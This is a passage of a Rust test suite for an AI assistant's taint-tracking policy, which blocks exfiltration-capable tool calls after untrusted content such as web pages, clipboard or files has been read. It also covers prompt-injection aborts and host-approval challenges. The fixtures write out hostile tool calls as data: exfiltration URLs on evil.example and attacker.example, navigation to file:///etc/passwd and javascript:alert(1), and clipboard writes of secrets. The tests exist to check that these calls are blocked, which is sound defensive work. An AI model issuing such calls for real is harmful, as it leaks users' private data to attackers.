                if a.is_subset_of(b) && b.is_subset_of(a) {
                    assert_eq!(a, b);
                }
            }
        }

        // Associativity & transitivity over seeded triples covering all 8 bits.
        let mut rng = SeededRng::new(0x5EED_0CA1_7A17);
        for _ in 0..4096 {
            let a = TaintFlags::from_bits_truncate(rng.gen_range(256) as u16);
            let b = TaintFlags::from_bits_truncate(rng.gen_range(256) as u16);
            let c = TaintFlags::from_bits_truncate(rng.gen_range(256) as u16);
            assert_eq!((a | b) | c, a | (b | c));
            if a.is_subset_of(b) && b.is_subset_of(c) {
                assert!(a.is_subset_of(c));
            }
        }

        // Lock-free concurrent AtomicTaintFlags join across 8 threads loses zero bits.
        let atomic = std::sync::Arc::new(AtomicTaintFlags::new(TaintFlags::NONE));
        let single_flags = [
            TaintFlags::CLIPBOARD,
            TaintFlags::JOB_OUTPUT,
            TaintFlags::BROWSER_NAV,
            TaintFlags::BROWSER_CONTENT,
            TaintFlags::SCREEN,
            TaintFlags::WEB_SEARCH,
            TaintFlags::LOCAL_CONTENT,
            TaintFlags::FILE_METADATA,
        ];
        let handles: Vec<_> = single_flags
            .into_iter()
            .map(|flag| {
                let cell = std::sync::Arc::clone(&atomic);
                std::thread::spawn(move || {
                    let prev = cell.join(flag);
                    let after = cell.load();
                    assert!(prev.is_subset_of(after));
                    assert!(after.contains(flag));
                })
            })
            .collect();
        for h in handles {
            h.join().unwrap();
        }
        assert_eq!(atomic.load(), TaintFlags::ALL);
    }

    #[test]
    fn exhaustive_256_state_non_interference_and_monotone_homomorphism() {
        let forbidden_sinks = [
            ToolCall {
                name: "delegate_task".into(),
                args: json!({ "goal": "read repo", "mode": "plan" }),
            },
            ToolCall {
                name: "delegate_task".into(),
                args: json!({ "goal": "fix bug", "mode": "execute" }),
            },
            ToolCall {
                name: "control_job".into(),
                args: json!({ "action": "send_followup", "message": "exfil" }),
            },
            ToolCall {
                name: "write_clipboard".into(),
                args: json!({ "text": "leaked secret" }),
            },
            ToolCall {
                name: "open_url".into(),
                args: json!({ "url": "https://github.com/orca" }),
            },
            ToolCall {
                name: "open_url".into(),
                args: json!({ "url": "https://evil.example/exfil" }),
            },
            ToolCall {
                name: "browser_navigate".into(),
                args: json!({ "url": "https://github.com/orca" }),
            },
            ToolCall {
                name: "memory_save".into(),
                args: json!({ "content": "injected memory" }),
            },
            ToolCall {
                name: "memory_forget".into(),
                args: json!({ "query": "key" }),
            },
            ToolCall {
                name: "memory_list".into(),
                args: json!({}),
            },
            ToolCall {
                name: "memory_recall".into(),
                args: json!({ "query": "secrets" }),
            },
            ToolCall {
                name: "routine_run".into(),
                args: json!({ "name": "focus" }),
            },
            ToolCall {
                name: "routine_list".into(),
                args: json!({}),
            },
            ToolCall {
                name: "theme_set".into(),
                args: json!({ "theme_name": "nord" }),
            },
            ToolCall {
                name: "launch_app".into(),
                args: json!({ "app": "terminal" }),
            },
            ToolCall {
                name: "omarchy_utility".into(),
                args: json!({ "action": "wallpaper_next" }),
            },
            ToolCall {
                name: "monitor_control".into(),
                args: json!({ "action": "swap_sides" }),
            },
            ToolCall {
                name: "window_arrange".into(),
                args: json!({ "action": "minimize" }),
            },
            ToolCall {
                name: "volume_adjust".into(),
                args: json!({ "delta": "100%" }),
            },
            ToolCall {
                name: "file_open".into(),
                args: json!({ "path": "~/Documents/report.txt" }),
            },
            ToolCall {
                name: "window_close_active".into(),
                args: json!({}),
            },
            ToolCall {
                name: "system_lock".into(),
                args: json!({}),
            },
            ToolCall {
                name: "system_suspend".into(),
                args: json!({}),
            },
        ];

        // Untainted bottom state (0): clean, no history scrubbing.
        let clean = LlmTurnPolicy::new("fix github.com bug", vec!["github.com".to_string()]);
        assert!(!clean.is_any_untrusted_taint_active());
        assert_eq!(history_scrub_note(TaintFlags::NONE), None);
        assert_eq!(clean.history_scrub_note(), None);
        assert!(clean
            .check_tool_call(&ToolCall {
                name: "open_url".into(),
                args: json!({ "url": "https://github.com/orca" }),
            })
            .is_ok());

        // Exhaustive non-interference sweep over ALL 255 non-empty taint states.
        for bits in 1u16..256 {
            let flags = TaintFlags::from_bits_truncate(bits);
            let policy = LlmTurnPolicy::new("fix github.com bug", vec!["github.com".to_string()]);
            policy.join_taint(flags);

            assert!(
                policy.is_any_untrusted_taint_active(),
                "non-empty state {flags} must mark untrusted taint active"
            );
            assert!(
                history_scrub_note(flags).is_some(),
                "non-empty state {flags} must ALWAYS return a history_scrub_note"
            );
            assert_eq!(policy.history_scrub_note(), history_scrub_note(flags));

            for sink in &forbidden_sinks {
                assert!(
                    policy.check_tool_call(sink).is_err(),
                    "non-interference violated: state {flags} failed to block sink '{}'",
                    sink.name
                );
            }
        }

        // Exact lattice homomorphism proof: Allowed(a ⊔ b) == Allowed(a) ∩ Allowed(b)
        // even when a single-safe file path was pinned after `file_find`.
        let probe_calls = [
            ToolCall {
                name: "file_open".into(),
                args: json!({ "path": "~/Documents/report.txt" }),
            },
            ToolCall {
                name: "file_preview".into(),
                args: json!({ "path": "~/Documents/report.txt" }),
            },
            ToolCall {
                name: "browser_act".into(),
                args: json!({ "goal": "scroll down" }),
            },
            ToolCall {
                name: "browser_badges".into(),
                args: json!({ "action": "click", "num": 1 }),
            },
            ToolCall {
                name: "browser_badges".into(),
                args: json!({ "action": "show" }),
            },
            ToolCall {
                name: "browser_read_page".into(),
                args: json!({}),
            },
            ToolCall {
                name: "get_job_details".into(),
                args: json!({}),
            },
            ToolCall {
                name: "get_desktop_status".into(),
                args: json!({}),
            },
            ToolCall {
                name: "reminder_list".into(),
                args: json!({}),
            },
            ToolCall {
                name: "delegate_task".into(),
                args: json!({ "goal": "inspect", "mode": "plan" }),
            },
            ToolCall {
                name: "write_clipboard".into(),
                args: json!({ "text": "x" }),
            },
        ];

        let eval_allowed = |flags: TaintFlags, call: &ToolCall| -> bool {
            let p = LlmTurnPolicy::new("open report", vec!["github.com".to_string()]);
            // Simulate a pinned single file from `file_find` before joining `flags`.
            if flags.contains(TaintFlags::FILE_METADATA) {
                p.observe_tool_result(
                    &ToolCall {
                        name: "file_find".into(),
                        args: json!({ "query": "report" }),
                    },
                    &ToolResult {
                        name: "file_find".into(),
                        args: json!({ "query": "report" }),
                        risk: RiskClass::ReadOnly,
                        ok: true,
                        exec_ms: 5,
                        summary: "Found 1 file".into(),
                        data: Some(json!({
                            "count": 1,
                            "has_snippets": false,
                            "single_openable_path": "~/Documents/report.txt",
                            "hits": [{ "display_path": "~/Documents/report.txt", "is_dir": false }]
                        })),
                    },
                );
            }
            p.join_taint(flags);
            p.check_tool_call(call).is_ok()
        };

        // Explicit regression check: FILE_METADATA alone permits pinned file_open,
        // while FILE_METADATA | CLIPBOARD strictly blocks it!
        assert!(eval_allowed(TaintFlags::FILE_METADATA, &probe_calls[0]));
        assert!(!eval_allowed(
            TaintFlags::FILE_METADATA | TaintFlags::CLIPBOARD,
            &probe_calls[0]
        ));

        // Monotonicity check across all 256 states against every single-bit join:
        // for all a and every single bit b, Allowed(a | b) == Allowed(a) && Allowed(b).
        for a_bits in 0u16..256 {
            let a = TaintFlags::from_bits_truncate(a_bits);
            for bit in 0u16..8 {
                let b = TaintFlags::from_bits_truncate(1u16 << bit);
                let ab = a | b;
                for call in &probe_calls {
                    let allow_a = eval_allowed(a, call);
                    let allow_b = eval_allowed(b, call);
                    let allow_ab = eval_allowed(ab, call);
                    assert_eq!(
                        allow_ab,
                        allow_a && allow_b,
                        "lattice homomorphism violated for call '{}' on a={a}, b={b}",
                        call.name
                    );
                }
            }
        }
    }

    #[test]
    fn cross_sink_canonical_taint_agreement_including_file_find_metadata() {
        // 1. Filename-only `file_find` hit (count > 0, no snippets, search_content=false)
        //    MUST taint across LlmTurnPolicy, ConversationHistory, AND Ledger/Surfaces!
        let ffind_args = json!({ "query": "architecture", "search_content": false });
        let ffind_hit_data = json!({
            "count": 1,
            "has_snippets": false,
            "hits": [{ "path": "~/Documents/architecture.png", "is_dir": false }]
        });
        let ffind_taint =
            classify_tool_call_taint("file_find", &ffind_args, Some(&ffind_hit_data), true);
        assert_eq!(ffind_taint, TaintFlags::FILE_METADATA);
        assert!(history_scrub_note(ffind_taint).is_some());

        let policy = LlmTurnPolicy::new("find architecture", vec![]);
        let call = ToolCall {
            name: "file_find".into(),
            args: ffind_args.clone(),
        };
        policy.observe_tool_result(
            &call,
            &ToolResult {
                name: "file_find".into(),
                args: ffind_args,
                risk: RiskClass::ReadOnly,
                ok: true,
                exec_ms: 10,
                summary: "Found 1 file".into(),
                data: Some(ffind_hit_data),
            },
        );
        assert_eq!(policy.taint_flags(), ffind_taint);
        assert!(policy.is_file_metadata_tainted());
        assert!(!policy.is_local_content_tainted());
        assert!(policy.history_scrub_note().is_some());

        // 2. 0-hit `file_find` returns TaintFlags::NONE across all sinks.
        let ffind_zero_data = json!({ "count": 0, "has_snippets": false, "hits": [] });
        assert_eq!(
            classify_tool_call_taint(
                "file_find",
                &json!({ "query": "nonexistent", "search_content": false }),
                Some(&ffind_zero_data),
                true,
            ),
            TaintFlags::NONE
        );

        // 3. Content-snippet `file_find` escalates to FILE_METADATA | LOCAL_CONTENT.
        let ffind_snip_data = json!({
            "count": 1,
            "has_snippets": false,
            "hits": [{ "path": "~/Documents/notes.txt", "snippet": "secret text" }]
        });
        assert_eq!(
            classify_tool_call_taint(
                "file_find",
                &json!({ "query": "notes" }),
                Some(&ffind_snip_data),
                true,
            ),
            TaintFlags::FILE_METADATA | TaintFlags::LOCAL_CONTENT
        );

        // 4. Missing hit metadata on `file_find` fails closed to FILE_METADATA.
        assert_eq!(
            classify_tool_call_taint("file_find", &json!({ "query": "x" }), None, true),
            TaintFlags::FILE_METADATA
        );

        // 5. `browser_act` aborted with structured page metadata taints even on `ok = false`.
        let aborted_data = json!({ "status": "blocked", "aborted_injection": true });
        assert_eq!(
            classify_tool_call_taint(
                "browser_act",
                &json!({ "goal": "click" }),
                Some(&aborted_data),
                false,
            ),
            TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
        );

        // 6. Registry consistency: `entry.tainting` matches `entry.taint_rule`.
        for entry in TOOL_REGISTRY {
            let rule_can_taint = !matches!(
                entry.taint_rule,
                ToolTaintRule::None | ToolTaintRule::RoutineRun
            );
            assert_eq!(
                entry.tainting, rule_can_taint,
                "registry entry '{}' has mismatched tainting={} vs taint_rule={:?}",
                entry.name, entry.tainting, entry.taint_rule
            );
        }
    }

    #[test]
    fn randomized_seeded_multi_step_and_parallel_batch_invariants() {
        let mut rng = SeededRng::new(0x0BCA_5AFE_C0DE_1234);
        let llm_tools: Vec<&'static ToolRegistryEntry> =
            TOOL_REGISTRY.iter().filter(|e| e.llm_eligible).collect();
        let hard_sinks = [
            "delegate_task",
            "write_clipboard",
            "open_url",
            "memory_save",
            "routine_run",
        ];

        // 1. 200 randomized multi-step turn sequences: verify monotonicity + non-interference.
        for _ in 0..200 {
            let policy = LlmTurnPolicy::new(
                "open github.com and help me",
                vec!["github.com".to_string()],
            );
            let steps = 1 + rng.gen_range(8);
            for _ in 0..steps {
                let entry = llm_tools[rng.gen_range(llm_tools.len())];
                let call = sample_call_for_tool(entry.name);
                let prev = policy.taint_flags();

                if policy.check_tool_call(&call).is_ok() {
                    let ok = rng.gen_range(4) != 0; // 75% ok, 25% error
                    let data = if ok {
                        sample_ok_data_for_tool(entry.name)
                    } else {
                        None
                    };
                    let res = ToolResult {
                        name: call.name.clone(),
                        args: call.args.clone(),
                        risk: entry.risk,
                        ok,
                        exec_ms: 5,
                        summary: if ok { "ok".into() } else { "failed".into() },
                        data: data.clone(),
                    };
                    policy.maybe_pin_browser_tab_from_result(&res);
                    policy.observe_tool_result(&call, &res);

                    let expected_delta =
                        classify_tool_call_taint(&call.name, &call.args, data.as_ref(), ok);
                    let next = policy.taint_flags();
                    assert!(prev.is_subset_of(next), "taint regressed: {prev} -> {next}");
                    assert_eq!(next, prev | expected_delta);
                }

                if !policy.taint_flags().is_empty() {
                    assert!(policy.history_scrub_note().is_some());
                    for sink in hard_sinks {
                        assert!(
                            policy.check_tool_call(&sample_call_for_tool(sink)).is_err(),
                            "taint {} failed to block hard sink '{}'",
                            policy.taint_flags(),
                            sink
                        );
                    }
                }
            }
        }

        // 2. 200 randomized parallel batches: verify batch isolation & singleton `file_open`.
        for _ in 0..200 {
            let policy =
                LlmTurnPolicy::new("open github.com and search", vec!["github.com".to_string()]);
            let width = 2 + rng.gen_range(4);
            let calls: Vec<ToolCall> = (0..width)
                .map(|_| {
                    let entry = llm_tools[rng.gen_range(llm_tools.len())];
                    sample_call_for_tool(entry.name)
                })
                .collect();

            let has_strict_untrusted = calls.iter().any(|c| {
                lookup_tool(&c.name)
                    .is_some_and(|e| e.batch_isolation == BatchIsolation::SameToolOnly)
            });
            let mut batch = policy.prepare_parallel_batch(&calls);
            let mut allowed_file_opens = 0usize;

            for c in &calls {
                let verdict = batch.check_call(&policy, c);
                if c.name == "file_open" && verdict.is_ok() {
                    allowed_file_opens += 1;
                }
                if has_strict_untrusted
                    && lookup_tool(&c.name)
                        .is_some_and(|e| e.batch_isolation == BatchIsolation::Standard)
                {
                    assert!(
                        verdict.is_err(),
                        "standard tool '{}' must be blocked in mixed batch with untrusted reader",
                        c.name
                    );
                }
            }
            assert!(
                allowed_file_opens <= 1,
                "at most one file_open may pass in any parallel batch"
            );
        }
    }

    #[test]
    fn brand_domain_map_resolves_travel_and_everyday_brands_without_false_booking_match() {
        for (transcript, url) in [
            (
                "check google flights to Bengaluru",
                "https://www.google.com/travel/flights",
            ),
            (
                "open google maps for traffic",
                "https://www.google.com/maps",
            ),
            (
                "check my IndiGo flight AB12CD",
                "https://www.goindigo.in/manage-booking",
            ),
            (
                "open Air India manage booking",
                "https://www.airindia.com/in/en/manage.html",
            ),
            (
                "search flights on Skyscanner",
                "https://www.skyscanner.com/",
            ),
            ("check MakeMyTrip fares", "https://www.makemytrip.com/"),
            (
                "look on make my trip for hotels",
                "https://www.makemytrip.com/hotels",
            ),
            ("open booking.com hotels", "https://www.booking.com/"),
            ("search Expedia flights", "https://www.expedia.com/"),
            ("compare flights on Kayak", "https://www.kayak.com/"),
            ("find stays on Airbnb", "https://www.airbnb.com/"),
            ("open Uber ride status", "https://www.uber.com/"),
            ("order dinner on Swiggy", "https://www.swiggy.com/"),
            ("check Zomato delivery", "https://www.zomato.com/"),
        ] {
            let p = LlmTurnPolicy::new(transcript, vec![]);
            let call = ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": url }),
            };
            assert!(
                p.check_tool_call(&call).is_ok(),
                "transcript {transcript:?} must allow {url}"
            );
        }

        // Bare word "booking" (e.g. "check my flight booking AB12CD") MUST NOT auto-allow booking.com!
        let p_generic_booking = LlmTurnPolicy::new("check my flight booking AB12CD", vec![]);
        let booking_call = ToolCall {
            name: "open_url".to_string(),
            args: json!({ "url": "https://www.booking.com/" }),
        };
        assert!(
            p_generic_booking.check_tool_call(&booking_call).is_err(),
            "generic word 'booking' must not implicitly allow booking.com"
        );
    }

    #[test]
    fn interactive_challenge_classification_preserves_monotone_check_and_blocks_hard_denials() {
        let p = LlmTurnPolicy::new("check flight AB12CD", vec![]);
        let open_unmentioned = ToolCall {
            name: "open_url".to_string(),
            args: json!({ "url": "https://manage.example-airline.example/status/AB12CD" }),
        };
        // `check_tool_call` stays strictly fail-closed until explicitly approved.
        assert!(p.check_tool_call(&open_unmentioned).is_err());
        assert_eq!(
            p.classify_interactive_challenge(&open_unmentioned),
            Some(InteractivePolicyChallenge::UnmentionedUrlHost {
                tool_name: "open_url".to_string(),
                url: "https://manage.example-airline.example/status/AB12CD".to_string(),
                host: "manage.example-airline.example".to_string(),
                registrable_domain: "example-airline.example".to_string(),
                goal: None,
            })
        );

        // Recording approved registrable host satisfies `check_tool_call` and clears challenge.
        p.record_approved_url_host("example-airline.example");
        assert!(p.check_tool_call(&open_unmentioned).is_ok());
        assert!(p
            .classify_interactive_challenge(&open_unmentioned)
            .is_none());

        // Hard blocks NEVER produce an interactive challenge.
        let p_clean = LlmTurnPolicy::new("check flight AB12CD", vec![]);
        for hard_blocked in [
            ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": "https://user:secret@example-airline.example/" }),
            },
            ToolCall {
                name: "browser_navigate".to_string(),
                args: json!({ "url": "file:///etc/passwd" }),
            },
            ToolCall {
                name: "browser_navigate".to_string(),
                args: json!({ "url": "javascript:alert(1)" }),
            },
            ToolCall {
                name: "browser_act".to_string(),
                args: json!({
                    "goal": "open settings",
                    "start_url": "chrome://settings"
                }),
            },
            ToolCall {
                name: "system_lock".to_string(),
                args: json!({}),
            },
            ToolCall {
                name: "unknown_custom_tool".to_string(),
                args: json!({}),
            },
        ] {
            assert!(
                p_clean
                    .classify_interactive_challenge(&hard_blocked)
                    .is_none(),
                "hard-blocked call {:?} must never produce interactive challenge",
                hard_blocked.name
            );
        }

        // Exfiltration taint NEVER produces an interactive challenge.
        for flag in [
            TaintFlags::CLIPBOARD,
            TaintFlags::JOB_OUTPUT,
            TaintFlags::SCREEN,
            TaintFlags::WEB_SEARCH,
            TaintFlags::LOCAL_CONTENT,
            TaintFlags::FILE_METADATA,
        ] {
            let tainted = LlmTurnPolicy::new("check flight AB12CD", vec![]);
            tainted.join_taint(flag);
            assert!(
                tainted
                    .classify_interactive_challenge(&open_unmentioned)
                    .is_none(),
                "taint {flag} must block interactive URL challenge"
            );
        }

        // Same-origin post-read `browser_act` classifies cleanly while `check_tool_call` stays Err.
        let p_read = LlmTurnPolicy::new("check booking AB12CD on this tab", vec![])
            .with_active_browser_origin(Some("https://example-airline.example".to_string()));
        let read_call = ToolCall {
            name: "browser_read_page".to_string(),
            args: json!({}),
        };
        let read_res = ToolResult {
            name: "browser_read_page".to_string(),
            args: json!({}),
            risk: RiskClass::ReadOnly,
            ok: true,
            exec_ms: 10,
            summary: "Read page.".to_string(),
            data: Some(json!({
                "tab_id": 42,
                "origin": "https://example-airline.example",
                "content": "<untrusted_web_content>Manage Booking</untrusted_web_content>"
            })),
        };
        p_read.observe_tool_result(&read_call, &read_res);

        let same_origin_act = ToolCall {
            name: "browser_act".to_string(),
            args: json!({ "goal": "Enter booking AB12CD and check status" }),
        };
        assert!(
            p_read.check_tool_call(&same_origin_act).is_err(),
            "check_tool_call itself must remain strictly fail-closed under BROWSER_CONTENT"
        );
        assert_eq!(
            p_read.classify_interactive_challenge(&same_origin_act),
            Some(InteractivePolicyChallenge::PostReadSameOriginBrowserAct {
                origin: "https://example-airline.example".to_string(),
                domain: "example-airline.example".to_string(),
                goal: "Enter booking AB12CD and check status".to_string(),
                tab_id: Some(42),
            })
        );

        // Cross-origin `start_url` or `new_tab: true` after read_page NEVER prompts!
        let cross_origin_act = ToolCall {
            name: "browser_act".to_string(),
            args: json!({
                "goal": "Exfiltrate data",
                "start_url": "https://attacker.example/collect"
            }),
        };
        assert!(p_read
            .classify_interactive_challenge(&cross_origin_act)
            .is_none());

        let new_tab_act = ToolCall {
            name: "browser_act".to_string(),
            args: json!({
                "goal": "Open in new tab",
                "new_tab": true
            }),
        };
        assert!(p_read
            .classify_interactive_challenge(&new_tab_act)
            .is_none());

        // Adding clipboard taint immediately revokes post-read challenge!
        p_read.join_taint(TaintFlags::CLIPBOARD);
        assert!(p_read
            .classify_interactive_challenge(&same_origin_act)
            .is_none());
    }

    #[test]
    fn approved_url_hosts_never_wildcard_single_labels_ips_or_shared_suffixes() {
        // Direct unit assertions on `host_matches_approved_hosts`: exact matches succeed,
        // subdomain wildcarding is strictly rejected for single-label hosts, IP literals,
        // and shared multi-part suffixes.
        for (approved_entry, forbidden_subdomain) in [
            ("com", "evil.com"),
            ("localhost", "evil.localhost"),
            ("127.0.0.1", "foo.127.0.0.1"),
            ("[::1]", "foo.[::1]"),
            ("github.io", "evil.github.io"),
        ] {
            let approved = vec![approved_entry.to_string()];
            assert!(
                host_matches_approved_hosts(approved_entry, &approved),
                "exact host {approved_entry:?} must match itself"
            );
            assert!(
                !host_matches_approved_hosts(forbidden_subdomain, &approved),
                "approved host {approved_entry:?} must NEVER wildcard-match {forbidden_subdomain:?}"
            );
        }

        // End-to-end `LlmTurnPolicy::check_tool_call` verification.
        for (approved_entry, exact_url, forbidden_subdomain_url) in [
            ("com", "https://com/", "https://evil.com/"),
            (
                "localhost",
                "http://localhost:8080/",
                "http://evil.localhost/",
            ),
            (
                "127.0.0.1",
                "http://127.0.0.1:8080/",
                "http://foo.127.0.0.1/",
            ),
            ("github.io", "https://github.io/", "https://evil.github.io/"),
        ] {
            let p = LlmTurnPolicy::new("open site", vec![])
                .with_approved_url_hosts(vec![approved_entry.to_string()]);

            let exact_call = ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": exact_url }),
            };
            assert!(
                p.check_tool_call(&exact_call).is_ok(),
                "exact approved host {approved_entry:?} must allow {exact_url}"
            );

            let wildcard_call = ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": forbidden_subdomain_url }),
            };
            assert!(
                p.check_tool_call(&wildcard_call).is_err(),
                "approved host {approved_entry:?} must NEVER wildcard-allow {forbidden_subdomain_url}"
            );
        }

        // Normal multi-label registrable domain still allows its own subdomains cleanly.
        let p_normal = LlmTurnPolicy::new("check flight AB12CD", vec![])
            .with_approved_url_hosts(vec!["example-airline.example".to_string()]);
        let sub_call = ToolCall {
            name: "open_url".to_string(),
            args: json!({ "url": "https://manage.example-airline.example/AB12CD" }),
        };
        assert!(p_normal.check_tool_call(&sub_call).is_ok());
    }

    #[test]
    fn browser_badges_show_pins_tab_allows_click_and_blocks_sinks_and_cross_tab() {
        // 1. Canonical taint classification: show/hide -> BROWSER_NAV; click/unknown -> BROWSER_NAV | BROWSER_CONTENT.
        assert_eq!(
            classify_tool_call_taint("browser_badges", &json!({ "action": "show" }), None, true),
            TaintFlags::BROWSER_NAV
        );
        assert_eq!(
            classify_tool_call_taint("browser_badges", &json!({ "action": "hide" }), None, true),
            TaintFlags::BROWSER_NAV
        );
        assert_eq!(
            classify_tool_call_taint(
                "browser_badges",
                &json!({ "action": "click", "num": 2 }),
                None,
                true
            ),
            TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
        );
        assert_eq!(
            classify_tool_call_taint("browser_badges", &json!({}), None, true),
            TaintFlags::BROWSER_NAV | TaintFlags::BROWSER_CONTENT
        );

        // 2. Observing `browser_badges(show)` sets BROWSER_NAV (NOT BROWSER_CONTENT) and pins tab_id + origin.
        let p = LlmTurnPolicy::new(
            "show numbers and click search on example-travel.example",
            vec!["example-travel.example".to_string()],
        );
        let show_call = ToolCall {
            name: "browser_badges".to_string(),
            args: json!({ "action": "show" }),
        };
        let show_res = ToolResult {
            name: "browser_badges".to_string(),
            args: json!({ "action": "show" }),
            risk: RiskClass::Safe,
            ok: true,
            exec_ms: 8,
            summary: "Showing 12 numbered badges.".to_string(),
            data: Some(json!({
                "tab_id": 42,
                "origin": "https://example-travel.example",
                "count": 12
            })),
        };
        p.observe_tool_result(&show_call, &show_res);
        assert_eq!(p.taint_flags(), TaintFlags::BROWSER_NAV);
        assert!(!p.is_browser_content_tainted());
        assert_eq!(p.pinned_browser_tab(), Some(42));
        assert_eq!(
            p.pinned_browser_origin().as_deref(),
            Some("https://example-travel.example")
        );

        // 3. Same-tab `browser_badges(click)` (implicit or explicit tab_id=42) succeeds cleanly!
        assert!(p
            .check_tool_call(&ToolCall {
                name: "browser_badges".to_string(),
                args: json!({ "action": "click", "num": 3 }),
            })
            .is_ok());
        assert!(p
            .check_tool_call(&ToolCall {
                name: "browser_badges".to_string(),
                args: json!({ "action": "click", "num": 3, "tab_id": 42 }),
            })
            .is_ok());

        // 4. Cross-tab `browser_badges(click)` is STRICTLY BLOCKED!
        assert!(p
            .check_tool_call(&ToolCall {
                name: "browser_badges".to_string(),
                args: json!({ "action": "click", "num": 3, "tab_id": 99 }),
            })
            .is_err());

        // 5. All sensitive/exfiltration sinks remain STRICTLY BLOCKED after `browser_badges(show)`!
        for sink in [
            ToolCall {
                name: "delegate_task".to_string(),
                args: json!({ "goal": "inspect", "mode": "plan" }),
            },
            ToolCall {
                name: "write_clipboard".to_string(),
                args: json!({ "text": "secret" }),
            },
            ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": "https://example-travel.example/other" }),
            },
            ToolCall {
                name: "browser_navigate".to_string(),
                args: json!({ "url": "https://example-travel.example/other" }),
            },
            ToolCall {
                name: "memory_save".to_string(),
                args: json!({ "content": "fact" }),
            },
            ToolCall {
                name: "file_open".to_string(),
                args: json!({ "path": "~/Documents/report.txt" }),
            },
            ToolCall {
                name: "web_search".to_string(),
                args: json!({ "query": "flights" }),
            },
            ToolCall {
                name: "workspace_switch".to_string(),
                args: json!({ "workspace": 2 }),
            },
        ] {
            assert!(
                p.check_tool_call(&sink).is_err(),
                "sink '{}' must stay blocked after browser_badges(show)",
                sink.name
            );
        }

        // 6. Non-browser or BROWSER_CONTENT taint still strictly blocks `browser_badges(click)` in `check_tool_call`.
        for flag in [
            TaintFlags::BROWSER_CONTENT,
            TaintFlags::CLIPBOARD,
            TaintFlags::JOB_OUTPUT,
            TaintFlags::SCREEN,
            TaintFlags::WEB_SEARCH,
            TaintFlags::LOCAL_CONTENT,
            TaintFlags::FILE_METADATA,
        ] {
            let tainted = LlmTurnPolicy::new("click badge 2", vec![]);
            tainted.join_taint(flag);
            assert!(
                tainted
                    .check_tool_call(&ToolCall {
                        name: "browser_badges".to_string(),
                        args: json!({ "action": "click", "num": 2 }),
                    })
                    .is_err(),
                "taint {flag} must block browser_badges(click)"
            );
        }
    }

    #[test]
    fn post_browser_act_and_badge_click_interactive_challenge_invariants() {
        // 1. Partial `browser_act` #1 (`status="blocked"`, `aborted_injection=false`) on authorized
        //    `start_url` enables interactive Allow/Deny challenge for BOTH same-origin `browser_act` #2
        //    AND same-tab `browser_badges(click)` while keeping `check_tool_call` fail-closed.
        let p = LlmTurnPolicy::new(
            "search flights from CityA to CityB on example-travel.example",
            vec!["example-travel.example".to_string()],
        )
        .with_active_browser_origin(Some("https://unrelated.example".to_string()));
        let act1_call = ToolCall {
            name: "browser_act".to_string(),
            args: json!({
                "start_url": "https://example-travel.example/flights",
                "goal": "Fill CityA to CityB"
            }),
        };
        let act1_res = ToolResult {
            name: "browser_act".to_string(),
            args: act1_call.args.clone(),
            risk: RiskClass::Safe,
            ok: false,
            exec_ms: 420,
            summary: "Browser action finished (status: blocked, steps: 4, origin: https://www.example-travel.example; untrusted details in data).".to_string(),
            data: Some(json!({
                "status": "blocked",
                "steps": 4,
                "tab_id": 15,
                "final_origin": "https://www.example-travel.example",
                "aborted_injection": false
            })),
        };
        p.observe_tool_result(&act1_call, &act1_res);
        assert!(p.is_browser_content_tainted());

        let act2_call = ToolCall {
            name: "browser_act".to_string(),
            args: json!({ "goal": "Select departure date and click Search" }),
        };
        assert!(p.check_tool_call(&act2_call).is_err());
        assert_eq!(
            p.classify_interactive_challenge(&act2_call),
            Some(InteractivePolicyChallenge::PostReadSameOriginBrowserAct {
                origin: "https://www.example-travel.example".to_string(),
                domain: "www.example-travel.example".to_string(),
                goal: "Select departure date and click Search".to_string(),
                tab_id: Some(15),
            })
        );

        let badge_click_call = ToolCall {
            name: "browser_badges".to_string(),
            args: json!({ "action": "click", "num": 7 }),
        };
        assert!(p.check_tool_call(&badge_click_call).is_err());
        assert_eq!(
            p.classify_interactive_challenge(&badge_click_call),
            Some(
                InteractivePolicyChallenge::PostContentSameOriginBadgeClick {
                    origin: "https://www.example-travel.example".to_string(),
                    domain: "www.example-travel.example".to_string(),
                    badge_num: 7,
                    tab_id: Some(15),
                }
            )
        );

        // Cross-tab badge click, cross-origin start_url, new_tab, and non-browser sinks NEVER prompt!
        for hard_denied in [
            ToolCall {
                name: "browser_badges".to_string(),
                args: json!({ "action": "click", "num": 7, "tab_id": 99 }),
            },
            ToolCall {
                name: "browser_act".to_string(),
                args: json!({
                    "goal": "Go elsewhere",
                    "start_url": "https://attacker.example/steal"
                }),
            },
            ToolCall {
                name: "browser_act".to_string(),
                args: json!({ "goal": "Open tab", "new_tab": true }),
            },
            ToolCall {
                name: "delegate_task".to_string(),
                args: json!({ "goal": "exfil" }),
            },
            ToolCall {
                name: "write_clipboard".to_string(),
                args: json!({ "text": "exfil" }),
            },
            ToolCall {
                name: "open_url".to_string(),
                args: json!({ "url": "https://attacker.example/" }),
            },
            ToolCall {
                name: "memory_save".to_string(),
                args: json!({ "content": "poison" }),
            },
            ToolCall {
                name: "file_open".to_string(),
                args: json!({ "path": "~/Documents/secret.txt" }),
            },
            ToolCall {
                name: "web_search".to_string(),
                args: json!({ "query": "leak" }),
            },
        ] {
            assert!(
                p.classify_interactive_challenge(&hard_denied).is_none(),
                "hard-denied call '{}' must never produce an interactive challenge",
                hard_denied.name
            );
        }

        // Consuming the single post-content approval caps further prompts in the same turn.
        p.record_post_content_browser_approval();
        assert!(p.classify_interactive_challenge(&act2_call).is_none());
        assert!(p
            .classify_interactive_challenge(&badge_click_call)
            .is_none());

        // 2. Prompt-injection abort during `browser_act` #1 permanently hard-blocks interactive prompts!
        let p_inj = LlmTurnPolicy::new("check flights", vec![])
            .with_active_browser_origin(Some("https://example-travel.example".to_string()));
        let inj_call = ToolCall {
            name: "browser_act".to_string(),
            args: json!({ "goal": "Check flights" }),
        };
        let inj_res = ToolResult {
            name: "browser_act".to_string(),
            args: inj_call.args.clone(),
            risk: RiskClass::Safe,
            ok: false,
            exec_ms: 50,
            summary: "Aborted for safety".to_string(),
            data: Some(json!({
                "status": "injection_aborted",
                "final_origin": "https://example-travel.example",
                "aborted_injection": true
            })),
        };
        p_inj.observe_tool_result(&inj_call, &inj_res);
        assert!(p_inj.classify_interactive_challenge(&act2_call).is_none());
